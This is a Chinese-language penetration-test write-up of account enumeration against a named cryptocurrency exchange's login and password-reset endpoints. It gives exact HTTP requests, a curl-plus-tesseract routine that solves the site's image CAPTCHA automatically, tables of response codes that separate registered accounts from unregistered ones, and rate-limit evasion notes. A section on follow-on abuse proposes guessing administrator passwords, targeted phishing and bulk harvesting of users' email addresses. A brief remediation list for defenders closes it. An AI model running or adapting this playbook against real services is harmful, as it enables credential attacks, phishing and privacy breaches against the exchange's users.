# bitkit.money 账号存在性枚举双入口（/login/ 用户名 · /lostpass/ 邮箱）

## 0. 速查：两个入口的 status_code 语义不同，别串表

| 入口 | 信号 | 存在 | 不存在 | 验证码未过 |
|---|---|---|---|---|
| `POST /premium_site_action-loginform.html` | `status_code` | `1`（HTTP 200 / len=1374，文案 «Ошибка! Неверная пара логин/пароль»） | `3`（200 / 1374，文案逐字相同） | `30`（len=1394） |
| `POST /premium_site_action-lostpass1.html` | `status_code` | 进入发信分支（无专用码） | `3` + «Ошибка! Этот e-mail не зарегистрирован»（200 / 1363B） | `30` |

⚠️ 同一个 `1` 在 lostpass 侧是 «Системная ошибка (код: anticsfr)»（yid 跨会话），与 login 侧的「用户存在」含义完全相反 —— 判据表必须按入口取。

## 1. 共用机制（两入口一致）

1. 匿名可达，无需账号/凭据；Cloudflare 前置但不拦这两个页面。
2. 先 GET 表单页，从 `<form action="...?meth=post&yid=<YID>&ynd=0&lang=ru">` 取 `yid`，同时拿到当轮题目与 6 张候选图。
3. 题目形如：`<div class="captcha_sci_title">…цифры <span>"<N>"</span>…</div>`，页面内 6 个 `<img class="sci_img" src="/wp-content/pn_uploads/captcha/<batch>_<id>.png" data-id="<id>">`。
4. 6 张图可匿名单独下载（50×50 PNG，约 0.5~1.5KB），本地 tesseract OCR 出每张数字，把等于 N 的 `data-id` **直接拼接**成 `captcha_sci`（如 `vOZfmt`）。这是**精确集合匹配**：提交全集 / 省略 / 填 0 / 只填一张，四种放宽全回 `status_code=30`。
5. `yid` 与 Cookie（PHPSESSID / premium_session_id）强绑定：换 cookie jar 立即返回 103B 的 «Системная ошибка (код: anticsfr)»。
6. 失败响应体自带下一轮题（`sk_answer` + `sk_images`），同会话可连续判定、不必重 GET 表单页；但每次判定仍需「下载 6 张新图 + 1 次 POST」≈ 7 请求。
7. 控速：实测串行 1.3s/请求、单入口 49 发无 429、无锁定；lostpass 侧另有观察约 40 发后 CF 回 429 / 5767B «Just a moment...»，退避后恢复。

## 2. 入口 A：/login/ 用户名存在性（status_code 1 vs 3）

### 2.1 取会话 + yid + 当轮题
```http
GET https://bitkit.money/login/ HTTP/2
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
```
→ `HTTP/2 200`，68925 bytes；表单 action 指向 `https://bitkit.money/premium_site_action-loginform.html?meth=post&yid=<YID>&ynd=0&lang=ru`；题干给出目标数字（例：`"3"`），页面内 6 个 `img.sci_img[data-id]`。

### 2.2 逐张下载 + OCR
```bash
for i in 1 2 3 4 5 6; do
  curl -sS --noproxy '*' -b cj.txt -A "$UA" \
    "https://bitkit.money/wp-content/pn_uploads/captcha/<batch>_<id>.png" -o tile_$i.png
  tesseract tile_$i.png - --psm 6 -c tessedit_char_whitelist=0123456789
done
```
实测 12/12 样本与人工读数一致（登录侧用 `--psm 6`；重置侧用 `--psm 10` 同样稳定）。

### 2.3 提交
```http
POST https://bitkit.money/premium_site_action-loginform.html?meth=post&yid=<YID>&ynd=0&lang=ru HTTP/2
Content-Type: application/x-www-form-urlencoded
Referer: https://bitkit.money/login/
X-Requested-With: XMLHttpRequest

return_url=&logmail=<待测用户名或邮箱>&pass=<任意错误口令>&user_pin=&captcha_sci=<OCR精确集>&submit=%D0%92%D0%BE%D0%B9%D1%82%D0%B8
```

### 2.4 三组对照（同一会话、验证码均有效、仅 logmail 不同）

| # | logmail | pass | HTTP | len | status_code | status_text |
|---|---|---|---|---|---|---|
| ① | `admin`（已确认存在的账号） | admin | 200 | 1374 | **1** | Ошибка! Неверная пара логин/пароль |
| ② | `administrator` | admin | 200 | 1374 | **3** | 同上（逐字相同） |
| ③ | `zzq9x7v3_never_exists_228@example.com`（绝不存在，阴性对照） | Irrelevant_9z! | 200 | 1374 | **3** | 同上（逐字相同） |

原始响应形如：
```json
{"status":"error","status_code":1,"status_text":"Ошибка! Неверная пара логин\/пароль","errors":[],"sk_answer":"...","sk_images":[...]}
```

⇒ `status_code=3` = 用户名不存在；`status_code=1` = 用户存在但口令错。HTTP 码、响应长度（1374B）、文案三者完全相同，**唯一可分信号是 status_code**。

### 2.5 已排除的替代解释
- **不是验证码失效**：未过验证码走 `status_code=30` / len=1394（四个放宽探针全回 30，证明该分支独立），三组对照都进了业务分支（len=1374）。
- **不是风控/锁定**：响应无 блок/превыш 类文案，前后请求全部正常，全程无 429。
- **不是字符集/格式校验**：`admin` 与 `administrator` 都是纯小写字母，前者回 1、后者回 3。

### 2.6 残留缺口（复用前先补这一发）
唯一未闭合的对照：`administrator`(13 字符) 比 `admin`(5 字符) 长，尚未用**等长的确知存在账号**校验。
**先跑一发已注册的等长用户名（如本项目注册的 `probe228`），预期 `status_code=1`；若返回 3，则说明 3 是长度规则而非存在性，本条 login 判据作废。**

## 3. 入口 B：/lostpass/ 邮箱注册状态（status_code=3）

### 3.1 取会话 + yid + 当轮题
```http
GET /lostpass/ HTTP/2
Host: <target>
User-Agent: <桌面 Chrome UA>
```
→ `HTTP/2 200`，67391B；`Set-Cookie: PHPSESSID=...; premium_session_id=...`；表单 action `https://<target>/premium_site_action-lostpass1.html?meth=post&yid=<YID>&ynd=0&lang=ru`；题干 `Выберите все картинки с изображением цифры "<N>"`；6 × `<img src=".../wp-content/pn_uploads/captcha/<num>_<data-id>.png" data-id="<data-id>">`。

### 3.2 图片下载 + OCR（同第 1 节）
```bash
tesseract tile.png - --psm 10 -c tessedit_char_whitelist=0123456789
# 实测：tile vOZ → '3'，tile fmt → '3'；题面目标为 "3" ⇒ captcha_sci=vOZfmt
```

### 3.3 提交
```http
POST /premium_site_action-lostpass1.html?meth=post&yid=<YID>&ynd=0&lang=ru HTTP/2
Host: <target>
Content-Type: application/x-www-form-urlencoded
Referer: https://<target>/lostpass/
Cookie: PHPSESSID=<同会话>

email=nobody-<RAND>%40example.com&captcha_sci=vOZfmt&submit=1
```
```http
HTTP/2 200
content-length: 1363

{"status":"error","status_code":"3","status_text":"Ошибка! Этот e-mail не зарегистрирован",
 "sk_answer":"Выберите все картинки ... \"3\" ...","sk_images":[6 张]}
```

### 3.4 判据表（唯一可用信号）
| status_code | status_text | 含义 |
|---|---|---|
| `3` | «Ошибка! Этот e-mail не зарегистрирован» | **邮箱未注册** |
| `30` | «Вы не выбрали все изображения каптчи» | 验证码未通过（空 / 只选部分） |
| `1` | «Системная ошибка (код: anticsfr)» | `yid` 跨会话，回 3.1 重取 |
| 其它 | — | 进入发送重置邮件分支 ⇒ **邮箱已注册** |

传输层阴性对照：
- 异域 `Host` 头 → HTTP 403 / 553B（Cloudflare 直接拒，未到源站）；
- `X-Forwarded-Host` 伪造 → 200 但 action 仍指向真实域（源站不信该头）；
- 约 40 发后 → 429 / 5767B «Just a moment...»，退避后单请求恢复 200。

不要把 HTTP 状态码或响应长度当判据：错误分支与成功分支都是 200，只有 `status_code` 可区分。

## 4. 影响与后续利用

- **login 入口**：零凭据判定任意 username/email 是否注册，可筛出有效管理员账号名（如 `admin`），用于定向的 ≤50 次/入口弱凭据验证或定向钓鱼。
- **lostpass 入口**：产出该交易所真实注册用户邮箱名单（可批量、可自动化、无人工）。
- 两入口交叉验证可提高名单准确度；单次判定成本约 7 请求。

## 5. 常见失败原因

1. 换会话不换 `yid`，或每次请求都重抓表单页 → `anticsfr`（103B，看起来像"接口坏了"）。
2. 只选了一部分图 → `status_code=30`，被误读成存在性信号。
3. **跨入口套用判据表**：把 login 的 `1`（用户存在）当成 lostpass 的 `1`（会话错误）。
4. 没做已存在账号/邮箱的阳性对照，把验证码错误码当结论。
5. 无节制并发 → 429 / CF 挑战页，误判为"不可达"。
6. 用 HTTP 码或响应长度判 —— login 两条分支都是 200/1374B，只有 `status_code` 可分。

## 6. 处置建议（给防守方）

- 登录失败统一返回同一 `status_code` 与文案，用户存在性不落到响应体（含 JSON 字段与长度）；
- 按 IP + 账号双维度限速，验证码设会话级重试上限与换图次数上限；
- 口令重置对所有邮箱统一响应，发送动作异步化；
- 验证码换用不可 OCR 的形态（行为/滑块/无图语义题），且答案与一次性 nonce 绑定。

## 7. 来源

- task#228 / finding_id=3087（/login/ 用户名枚举）、finding_id=3039（/lostpass/ 邮箱枚举），`finding_checks.verdict=verified`、`findings.status=confirmed`。
- 复现脚本落于任务目录：`probe_gate.py`、`brute2.py`、`brute3.py`、`probe_sc3.py`。